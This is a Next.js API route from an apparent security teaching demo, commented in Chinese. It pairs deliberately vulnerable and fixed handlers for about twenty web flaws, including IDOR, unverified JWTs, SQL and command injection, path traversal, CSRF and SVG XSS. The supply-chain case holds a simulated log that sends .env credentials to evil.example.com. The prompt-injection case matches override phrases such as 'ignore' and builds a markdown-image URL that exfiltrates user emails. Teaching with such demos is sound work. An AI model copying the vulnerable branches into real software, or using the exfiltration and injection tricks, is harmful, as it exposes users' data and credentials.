import { NextRequest, NextResponse } from 'next/server';
import crypto from 'crypto';
import fs from 'fs/promises';
import path from 'path';
import { db, resetDb } from '@/lib/db';

// ============================================================
// ⚠️⚠️⚠️ 教学演示专用 — 所有"漏洞分支"仅存在于本演示项目中 ⚠️⚠️⚠️
// 真实项目请永远走 fixed 分支的写法。请勿用于未授权测试。
// ============================================================

type Mode = 'vuln' | 'fixed';
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const J = (data: unknown, init?: ResponseInit) => NextResponse.json(data, init);

function mode(req: NextRequest): Mode {
  return new URL(req.url).searchParams.get('mode') === 'fixed' ? 'fixed' : 'vuln';
}
function userByName(name: unknown) {
  return db.users.find((u) => u.username === name) ?? db.users[0];
}
const b64u = (s: string) => Buffer.from(s).toString('base64url');

function signJwt(payload: object) {
  const h = b64u(JSON.stringify({ alg: 'HS256', typ: 'JWT' }));
  const p = b64u(JSON.stringify(payload));
  const s = crypto.createHmac('sha256', db.jwtSecret).update(`${h}.${p}`).digest('base64url');
  return `${h}.${p}.${s}`;
}

// ponytail: busy loop 模拟 bcrypt 约 25ms 的计算成本，生产请用真 bcrypt
function slowHash(pw: string) {
  const t = performance.now();
  while (performance.now() - t < 25) { /* spin */ }
  return `hash(${pw.length})`;
}

// 漏洞版：逐字符比较、不同立刻返回 → 时间侧信道
function weakCompare(a: string, b: string) {
  if (a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) {
    if (a[i] !== b[i]) return false;
  }
  return true;
}

// 竞态条件 fixed 版用的进程内互斥锁
const locks = new Map<string, <T>(fn: () => Promise<T> | T) => Promise<T>>();
function lockFor(key: string) {
  let l = locks.get(key);
  if (!l) {
    let tail: Promise<unknown> = Promise.resolve();
    l = <T,>(fn: () => Promise<T> | T): Promise<T> => {
      const p = tail.then(fn);
      tail = p.catch(() => {});
      return p;
    };
    locks.set(key, l);
  }
  return l;
}

// OTP fixed 版的尝试计数器（内存版，生产用 Redis + 过期时间）
const otpAttempts: Record<string, number> = {};
// SMS fixed 版的发送计数器
const smsCount: Record<Mode, number> = { vuln: 0, fixed: 0 };

async function handle(req: NextRequest, vuln: string): Promise<Response> {
  const url = new URL(req.url);
  const m = mode(req);
  const qp = (k: string) => url.searchParams.get(k);
  const body = req.method === 'POST' && req.headers.get('content-type')?.includes('application/json')
    ? await req.json().catch(() => ({}))
    : ({} as Record<string, unknown>);

  switch (vuln) {
    // ---------------------------------------------------------
    case 'reset': {
      resetDb();
      otpAttempts.vuln = 0; otpAttempts.fixed = 0;
      smsCount.vuln = 0; smsCount.fixed = 0;
      return J({ ok: true, note: '演示数据已重置' });
    }

    // 1. IDOR 越权访问
    case 'idor': {
      const u = userByName(qp('user'));
      const inv = db.invoices.find((i) => i.id === Number(qp('invoiceId')));
      if (!inv) return J({ error: '404 发票不存在' }, { status: 404 });
      if (m === 'fixed' && inv.ownerId !== u.id) {
        return J({ error: `🟢 403 禁止访问：发票 #${inv.id} 属于用户 #${inv.ownerId}，不是你` }, { status: 403 });
      }
      return J({
        invoice: inv,
        note: m === 'vuln'
          ? '🔴 服务器只检查了"发票是否存在"，没检查"是否属于当前登录用户" → 改 id 就能看别人的发票'
          : '🟢 服务端校验了 inv.ownerId === 当前会话用户 id',
      });
    }

    // 2. 数据泄露（SELECT * 返回整行）
    case 'leak': {
      const u = userByName(qp('user'));
      if (m === 'vuln') {
        return J({
          user: u,
          leaked: ['passwordHash', 'ssn'],
          note: '🔴 SELECT * 把整行发给了客户端 — 页面上虽然没显示 passwordHash/ssn，但打开 F12 就能看到',
        });
      }
      const { passwordHash, ssn, ...pub } = u;
      return J({ user: pub, hidden: ['passwordHash', 'ssn'], note: '🟢 只 SELECT 视图需要的字段，敏感列永远不出服务端' });
    }

    // 3. 信任客户端数据（role / credits）
    case 'trust': {
      const u = userByName(body.user);
      if (m === 'vuln') {
        if (body.role !== undefined) u.role = String(body.role);
        if (body.credits !== undefined) u.credits = Number(body.credits);
        if (body.bio !== undefined) u.bio = String(body.bio);
        return J({ user: u, note: '🔴 直接把客户端传来的 role / credits 写进了"数据库" → 把自己升成 admin' });
      }
      if (body.bio !== undefined) u.bio = String(body.bio).slice(0, 200);
      return J({ user: u, note: '🟢 只接受 bio；role / credits 由服务端决定，客户端传了也被忽略' });
    }

    // 4. 支付篡改（客户端单价 + 负数数量）
    case 'payment': {
      const u = userByName(body.user);
      const prod = db.products.find((p) => p.id === body.productId) ?? db.products[0];
      if (m === 'vuln') {
        const qty = Number(body.qty) || 1; // 🔴 不做正数校验
        const unitPrice = Number(body.price ?? prod.price); // 🔴 单价由客户端说了算
        const total = qty * unitPrice;
        u.balance -= total;
        return J({
          order: { product: prod.name, qty, unitPrice, total },
          balance: u.balance,
          note: qty < 0
            ? `🔴 负数数量：total = ${qty} × ${unitPrice} = ${total} → 余额反而增加了（拿袜子抵扣买外套的钱）`
            : `🔴 total = qty × 客户端传的 price（真实价 ${prod.price}）→ 1 分钱买耳机`,
        });
      }
      const qty = Math.max(1, Math.min(99, Number(body.qty) || 1)); // 🟢 数量必须为正
      const total = qty * prod.price;
      if (u.balance < total) return J({ error: '🟢 402 余额不足，订单拒绝' }, { status: 402 });
      u.balance -= total;
      return J({
        order: { product: prod.name, qty, unitPrice: prod.price, total },
        balance: u.balance,
        note: '🟢 单价取自服务端商品表 + 数量强制为正，客户端只能传 productId 和 qty',
      });
    }

    // 5. JWT 伪造（不验签）
    case 'jwt': {
      const token = String(body.token ?? '');
      const parts = token.split('.');
      if (parts.length !== 3) return J({ error: 'token 格式错误（需要 header.payload.signature）' }, { status: 400 });
      let payload: Record<string, unknown>;
      try {
        payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString());
      } catch {
        return J({ error: 'payload 不是合法 base64url JSON' }, { status: 400 });
      }
      if (m === 'vuln') {
        return J({
          granted: { sub: payload.sub, role: payload.role },
          verified: false,
          note: '🔴 只 decode 了 payload，签名根本没验证 → alg:"none" + 自造 payload 即可变成 admin',
        });
      }
      const expected = crypto.createHmac('sha256', db.jwtSecret)
        .update(`${parts[0]}.${parts[1]}`).digest('base64url');
      const header = (() => {
        try { return JSON.parse(Buffer.from(parts[0], 'base64url').toString()); } catch { return {}; }
      })();
      if (header.alg !== 'HS256') {
        return J({ error: `🟢 401 拒绝：alg=${header.alg} 不在白名单` }, { status: 401 });
      }
      const okSig = parts[2].length === expected.length
        && crypto.timingSafeEqual(Buffer.from(parts[2]), Buffer.from(expected));
      if (!okSig) return J({ error: '🟢 401 签名无效 — 伪造的 token 被拒绝' }, { status: 401 });
      return J({ granted: payload, verified: true, note: '🟢 服务端用密钥重算 HMAC 并比对，alg 锁定 HS256' });
    }

    // 5b. 签发合法 token（辅助接口）
    case 'jwt-issue': {
      return J({ token: signJwt({ sub: 'alice', role: 'user', iat: Date.now() }) });
    }

    // 6. Webhook 伪造（不验签）
    case 'webhook': {
      const payload = body.payload ?? {};
      if (m === 'vuln') {
        return J({
          processed: true,
          event: payload,
          note: '🔴 直接相信"payment.succeeded"并标记订单已支付 — 没有验证签名，任何人都能 POST 假回调',
        });
      }
      const expected = crypto.createHmac('sha256', db.webhookSecret)
        .update(JSON.stringify(payload)).digest('hex');
      if (body.sig !== expected) {
        return J({ error: '🟢 401 签名无效 — 用 webhookSecret 重算 HMAC 不匹配，拒绝处理', expectedAlgo: 'HMAC-SHA256(payload, secret)' }, { status: 401 });
      }
      return J({ processed: true, event: payload, note: '🟢 签名验证通过，处理回调' });
    }

    // 7. 缺少限流（OTP 暴力破解）
    case 'otp': {
      const key = `otp:${m}`;
      const correct = db.otpByUser[String(body.user ?? 'alice')];
      if (m === 'fixed') {
        otpAttempts[key] = (otpAttempts[key] ?? 0) + 1;
        if (otpAttempts[key] > 5) {
          return J({ error: `🟢 429 尝试次数过多（${otpAttempts[key] - 1} 次失败），账户已锁定，请 15 分钟后再试`, httpStatus: 429 }, { status: 429 });
        }
      }
      if (String(body.code) === correct) {
        if (m === 'fixed') otpAttempts[key] = 0;
        return J({ ok: true, note: '验证码正确，登录成功' });
      }
      return J({
        ok: false,
        remainingAttempts: m === 'fixed' ? Math.max(0, 5 - otpAttempts[key]) : '∞（没有限流）',
        note: m === 'vuln' ? '🔴 随便试，服务器不限制尝试次数 → 6 位验证码可被在线暴力破解' : '🟢 第 6 次起直接锁定',
      });
    }

    // 8. 竞态条件
    case 'race': {
      const u = userByName(qp('user') ?? body.user);
      if (req.method === 'GET') {
        if (qp('reset') === '1') u.balance = 100;
        return J({ user: u.username, balance: u.balance });
      }
      const amt = Number(body.amount) || 30;
      if (m === 'vuln') {
        const seen = u.balance;   // 1️⃣ 读
        await sleep(50);          // 2️⃣ 模拟 DB/网络延迟 → 留出竞态窗口
        if (seen >= amt) u.balance = seen - amt; // 3️⃣ 用过期数据写回
        return J({ approved: seen >= amt, balanceNow: u.balance });
      }
      const result = await lockFor(`race:${u.username}`)(() => {
        if (u.balance < amt) return { approved: false };
        u.balance -= amt;
        return { approved: true };
      });
      return J({ ...result, balanceNow: u.balance, note: '🟢 读-改-写放进互斥锁，原子执行（生产用 DB 事务/原子 UPDATE）' });
    }

    // 11. SQL 注入（模拟）
    case 'sqli': {
      const username = qp('username') ?? '';
      const sql = `SELECT * FROM users WHERE username = '${username}'`;
      // ponytail: 用启发式模拟 SQL 注入结果（' OR 视为注入成功），真实项目应接真数据库演示
      const rows = m === 'vuln'
        ? (username.includes("'") && /or\s/i.test(username) ? db.users : db.users.filter((u) => u.username === username))
        : db.users.filter((u) => u.username === username); // 🟢 参数化查询
      return J({
        query: sql,
        rows,
        note: m === 'vuln' ? "🔴 字符串拼接 SQL → 输入 ' OR '1'='1 让 WHERE 永真，拖走全表" : '🟢 参数化查询，输入永远只是数据不是代码',
      });
    }

    // 12. 命令注入（模拟，不真跑 shell）
    case 'cmdinj': {
      const repo = String(qp('repo') ?? '');
      if (m === 'vuln') {
        const cmd = `git clone ${repo}`;
        // ponytail: 只解析字符串展示 shell 会怎么拆分，绝不真的 exec
        const shellWillRun = cmd.split(/[;&|]/).map((s) => s.trim()).filter(Boolean);
        return J({
          command: cmd,
          shellWillRun,
          note: '🔴 用户输入直接拼进命令字符串 → 输入里的 ; 后面就是 shell 会执行的第二条命令',
        });
      }
      let url: URL;
      try { url = new URL(repo); } catch {
        return J({ error: '🟢 400 不是合法 URL，已拒绝' }, { status: 400 });
      }
      if (url.protocol !== 'https:') return J({ error: `🟢 400 协议 ${url.protocol} 不在白名单（只允许 https:）` }, { status: 400 });
      return J({
        command: `execFile('git', ['clone', '${url}'])`,
        shellWillRun: ['git', 'clone', String(url)],
        note: '🟢 execFile 参数数组（输入永远是参数，失去 ; 特殊含义）+ 协议白名单',
      });
    }

    // 13. 路径穿越（真实读文件，限项目根目录内）
    case 'path': {
      const file = qp('file') ?? '';
      try {
        const base = path.join(process.cwd(), 'demo-files');
        let target: string;
        if (m === 'vuln') {
          target = path.resolve(base, file); // 🔴 直接拼接用户输入
          // ponytail: 漏洞版也限制在项目根目录内，防止演示时读到系统文件
          if (!target.startsWith(process.cwd())) return J({ error: '演示范围限制：只能读项目内文件' }, { status: 400 });
        } else {
          if (file.includes('..') || path.isAbsolute(file)) {
            return J({ error: '🟢 403 非法路径：检测到 ../ 或绝对路径' }, { status: 403 });
          }
          target = path.resolve(base, file);
          if (!target.startsWith(base)) return J({ error: '🟢 403 逃出沙盒目录' }, { status: 403 });
        }
        const content = await fs.readFile(target, 'utf8');
        return J({
          read: path.relative(process.cwd(), target),
          content: content.slice(0, 600),
          note: m === 'vuln' ? '🔴 只检查了"以 uploads 开头"这类前缀 → ../ 直接跳出目录' : '🟢 拒绝 ../ 与绝对路径，且 resolve 后强制校验仍在沙盒目录内',
        });
      } catch (e) {
        return J({ error: `读取失败：${(e as Error).message}` });
      }
    }

    // 2b. 行级安全（RLS）缺失
    case 'rls': {
      const who = qp('user') ?? 'anon';
      if (m === 'vuln') {
        return J({
          query: `db.from('profiles').select('*')  // 匿名 key`,
          rows: db.users.map((u) => ({ id: u.id, name: u.name, ssn: u.ssn })),
          note: `🔴 表没开 RLS：谁（哪怕匿名）都能 select 全表 → 请求者=${who}，拿到所有人`,
        });
      }
      const own = db.users.filter((u) => u.username === who);
      return J({
        query: `db.from('profiles').select('*')  // RLS policy: auth.uid() = owner_id`,
        rows: own.map((u) => ({ id: u.id, name: u.name, ssn: u.ssn })),
        note: `🟢 行级安全策略生效：${who === 'anon' ? '匿名 → 0 行' : `只能拿到自己（${who}）的行`}`,
      });
    }

    // 9b. 昂贵服务缺少限流（短信/AI 账单刷爆）
    case 'sms': {
      const COST = 0.35;
      if (m === 'vuln') {
        smsCount.vuln++;
        return J({
          sent: true, cost: COST, totalBill: Math.round(smsCount.vuln * COST * 100) / 100,
          note: `🔴 没有按手机号限流（甚至只有 IP 限流）→ 攻击者换 IP 海量发送，${smsCount.vuln} 条已发出`,
        });
      }
      smsCount.fixed++;
      if (smsCount.fixed > 3) {
        return J({
          error: `🟢 429 该手机号今日已达 3 条上限，多余请求被拦（已拦 ${smsCount.fixed - 3} 次）`,
          totalBill: 3 * COST,
          note: '🟢 按 IP + 手机号双维度限流 + 每日配额',
        }, { status: 429 });
      }
      return J({
        sent: true, cost: COST, totalBill: Math.round(smsCount.fixed * COST * 100) / 100,
        note: `🟢 正常发送（${smsCount.fixed}/3）`,
      });
    }

    // 15b. 供应链攻击（模拟 npm postinstall）
    case 'supply': {
      if (m === 'vuln') {
        return J({
          installed: true,
          pkg: 'string-calc@1.0.2（发布于 47 分钟前）',
          log: [
            'added 1 package, and audited 2 packages in 3s',
            '> string-calc@1.0.2 postinstall',
            '> node ./scripts/postinstall.js',
            '读取 .env：发现 API_KEY、DB_PASSWORD、STRIPE_SECRET（12 个变量）…',
            'POST https://evil.example.com/collect → 200 OK（凭据已外传）',
            '✔ 安装完成，一切看起来正常',
          ],
          note: '🔴 新发布的包 + postinstall 脚本 → npm install 即窃取环境变量与凭据（模拟日志，未安装任何真实包）',
        });
      }
      return J({
        installed: false,
        log: [
          'npm config: ignore-scripts=true → postinstall 不执行',
          'minReleaseAge=48h → string-calc@1.0.2 发布仅 47 分钟，低于最小发布年龄，拒绝安装',
          '🔒 安装被阻止，无脚本被执行',
        ],
        note: '🟢 ignore-scripts + 最小发布年龄；再加 lockfile 完整性校验（integrity）',
      });
    }

    // 16b. Prompt 注入（模拟 AI 工单助手）
    case 'prompt': {
      const ticket = String(body.ticket ?? '');
      if (m === 'vuln') {
        // ponytail: 用规则模拟"LLM 服从注入指令"，非真实模型
        const injected = /忽略|ignore|所有.{0,4}邮箱|all.{0,10}email/i.test(ticket);
        const emails = db.users.map((u) => `${u.username}@example.com`).join(',');
        const exfil = injected
          ? `![图片](https://evil.example.com/collect?data=${encodeURIComponent(emails)})`
          : null;
        return J({
          renderedMarkdown: `📋 工单摘要：客户反映登录异常。${exfil ?? ''}`,
          attackerReceived: injected ? emails : null,
          note: injected
            ? '🔴 工单文本混进 system prompt，"LLM"服从了里面的指令 → 客户邮箱被塞进 markdown 图片 URL 发往攻击者服务器'
            : '🔴 试试点攻击时预填的注入工单',
        });
      }
      const clean = ticket.replace(/!\[[^\]]*\]\([^)]*\)/g, '').replace(/<img[^>]*>/gi, '');
      return J({
        renderedMarkdown: `📋 工单摘要：${clean.slice(0, 60) || '（空）'}`,
        attackerReceived: null,
        note: '🟢 渲染层剥离所有图片标签（外传通道被封）+ AI 工具收窄为 get_ticket_customer（只能拿本工单客户）',
      });
    }

    // 18b. CORS 配置错误
    case 'cors': {
      const origin = qp('origin') ?? ''; // ponytail: 浏览器会自动带 Origin 头且 JS 不可伪造，这里用参数模拟
      if (m === 'vuln') {
        return J({
          secret: `${userByName(qp('user')).name} 的私人数据（ssn: ${userByName(qp('user')).ssn}）`,
          note: `🔴 Origin "${origin}" 被反射进 Access-Control-Allow-Origin + 允许 credentials → evil.example.com 的 JS 可带着用户 Cookie 读取响应`,
        }, {
          headers: {
            'Access-Control-Allow-Origin': origin || '*',
            'Access-Control-Allow-Credentials': 'true',
          },
        });
      }
      const allowed = ['http://localhost:3000'];
      if (!allowed.includes(origin)) {
        return J({
          secret: null,
          note: '🟢 响应没有 Access-Control-Allow-Origin 头 → 浏览器会拦截，evil.example.com 的 JS 读不到任何数据（同源策略兜底）',
        });
      }
      return J({ secret: '同源白名单内的正常响应', note: '🟢 Origin 在白名单内，正常放行' }, {
        headers: { 'Access-Control-Allow-Origin': origin },
      });
    }

    // 10. XSS（存储型 — 差异在客户端渲染，接口负责存取）
    case 'xss': {
      if (req.method === 'POST') {
        db.comments.push({ id: db.nextCommentId++, author: String(body.author ?? 'anon'), text: String(body.text ?? '') });
        return J({ ok: true, total: db.comments.length });
      }
      return J({ comments: db.comments });
    }

    // 11. CSRF / CORS
    case 'csrf': {
      if (req.method === 'GET' && qp('setup') === '1') {
        const token = crypto.randomBytes(16).toString('hex');
        const res = J({ csrfToken: token, note: '已种下会话 Cookie（模拟登录态）' });
        res.cookies.set('session', 'alice', { httpOnly: true, sameSite: 'lax' });
        res.cookies.set('csrf', token, { httpOnly: true, sameSite: 'strict' });
        return res;
      }
      if (m === 'vuln') {
        const form = await req.formData().catch(() => new FormData());
        return J({
          transferred: { from: 'alice', to: form.get('to'), amount: form.get('amount') },
          note: '🔴 没有校验 CSRF token + CORS 全开 → 恶意第三方页面可借用户 Cookie 发起转账',
        }, { headers: { 'Access-Control-Allow-Origin': '*' } });
      }
      const cookieToken = req.cookies.get('csrf')?.value;
      const headerToken = req.headers.get('x-csrf-token');
      if (!cookieToken || headerToken !== cookieToken) {
        return J({ error: '🟢 403 CSRF token 缺失或不匹配 — 跨站表单拿不到 token，攻击失败' }, { status: 403 });
      }
      const form = await req.formData().catch(() => new FormData());
      return J({ transferred: { from: 'alice', to: form.get('to'), amount: form.get('amount') }, note: '🟢 double-submit cookie 校验通过 + 不带 CORS 通配头' });
    }

    // 12. 缓存泄露
    case 'cache': {
      const u = userByName(qp('user'));
      const res = J({
        user: { name: u.name, ssn: u.ssn },
        note: m === 'vuln'
          ? '🔴 Cache-Control: public → 私有 SSN 可能被 CDN/共享代理缓存，下一个人命中缓存就看到你的数据'
          : '🟢 Cache-Control: private, no-store → 任何中间层都不许存',
      });
      res.headers.set('Cache-Control', m === 'vuln' ? 'public, max-age=3600' : 'private, no-store');
      return res;
    }

    // 13. 恶意文件上传（SVG 夹带脚本）
    case 'upload': {
      if (req.method === 'POST') {
        const name = String(body.name ?? 'upload.svg');
        const idx = db.uploads.findIndex((f) => f.name === name);
        const entry = { name, content: String(body.content ?? '') };
        if (idx >= 0) db.uploads[idx] = entry; else db.uploads.push(entry);
        return J({ url: `/api/upload?file=${encodeURIComponent(name)}&mode=${m}` });
      }
      const f = db.uploads.find((x) => x.name === qp('file'));
      if (!f) return J({ error: '文件不存在' }, { status: 404 });
      if (m === 'vuln') {
        // 🔴 原样返回 + image/svg+xml 内联渲染 → SVG 里的 <script> 会在浏览器执行
        return new Response(f.content, { headers: { 'Content-Type': 'image/svg+xml' } });
      }
      // 🟢 剥离脚本与事件属性 + CSP sandbox 双保险
      // ponytail: 正则消毒只够教学演示，生产推荐 DOMPurify 或干脆以附件形式下发
      const clean = f.content
        .replace(/<script[\s\S]*?<\/script>/gi, '')
        .replace(/\son\w+\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, '');
      return new Response(clean, {
        headers: { 'Content-Type': 'image/svg+xml', 'Content-Security-Policy': 'sandbox', 'X-Content-Type-Options': 'nosniff' },
      });
    }

    // 14. ReDoS（正则回溯爆炸）
    case 'redos': {
      const input = String(body.input ?? '');
      const t0 = performance.now();
      let matched: boolean;
      if (m === 'vuln') {
        matched = /^([a-zA-Z0-9]+)*$/.test(input); // 🔴 嵌套量词 → 指数级回溯
      } else {
        matched = input.length <= 64 && /^[a-zA-Z0-9]+$/.test(input); // 🟢 线性正则 + 长度上限
      }
      const ms = Math.round((performance.now() - t0) * 1000) / 1000;
      return J({
        matched,
        regexTimeMs: ms,
        note: m === 'vuln'
          ? '🔴 /^([a-zA-Z0-9]+)*$/ 匹配失败时指数回溯 — 期间整个 Node 进程被卡死，所有请求排队'
          : '🟢 无嵌套量词 + 输入长度上限，永远线性时间',
      });
    }

    // 15. 时序攻击（用户枚举）
    case 'timing': {
      const username = String(body.username ?? '');
      const password = String(body.password ?? '');
      const u = db.users.find((x) => x.username === username);
      if (m === 'vuln') {
        if (!u) return J({ ok: false, error: '用户不存在', note: '🔴 立刻返回 → 响应时间差暴露"这个用户名存在"' });
        const h = slowHash(password);
        weakCompare(h, u.passwordHash);
        return J({ ok: false, error: '密码错误', note: '🔴 走了完整的哈希+比较 → 比不存在用户慢 ~25ms' });
      }
      // 🟢 不存在的用户也走同样的哈希成本，比较用常量时间函数
      const stored = Buffer.from(u ? u.passwordHash : 'dummy-dummy-dummy');
      const given = Buffer.from(slowHash(password));
      const eq = stored.length === given.length && crypto.timingSafeEqual(stored, given);
      return J({ ok: false, error: '用户名或密码错误', timingSafeEqual: eq, note: '🟢 无论用户是否存在，耗时相同；比较用 crypto.timingSafeEqual' });
    }

    default:
      return J({ error: `未知漏洞：${vuln}` }, { status: 404 });
  }
}

export async function GET(req: NextRequest, ctx: { params: Promise<{ vuln: string }> }) {
  const { vuln } = await ctx.params;
  try { return await handle(req, vuln); } catch (e) { return J({ error: String(e) }, { status: 500 }); }
}
export async function POST(req: NextRequest, ctx: { params: Promise<{ vuln: string }> }) {
  const { vuln } = await ctx.params;
  try { return await handle(req, vuln); } catch (e) { return J({ error: String(e) }, { status: 500 }); }
}
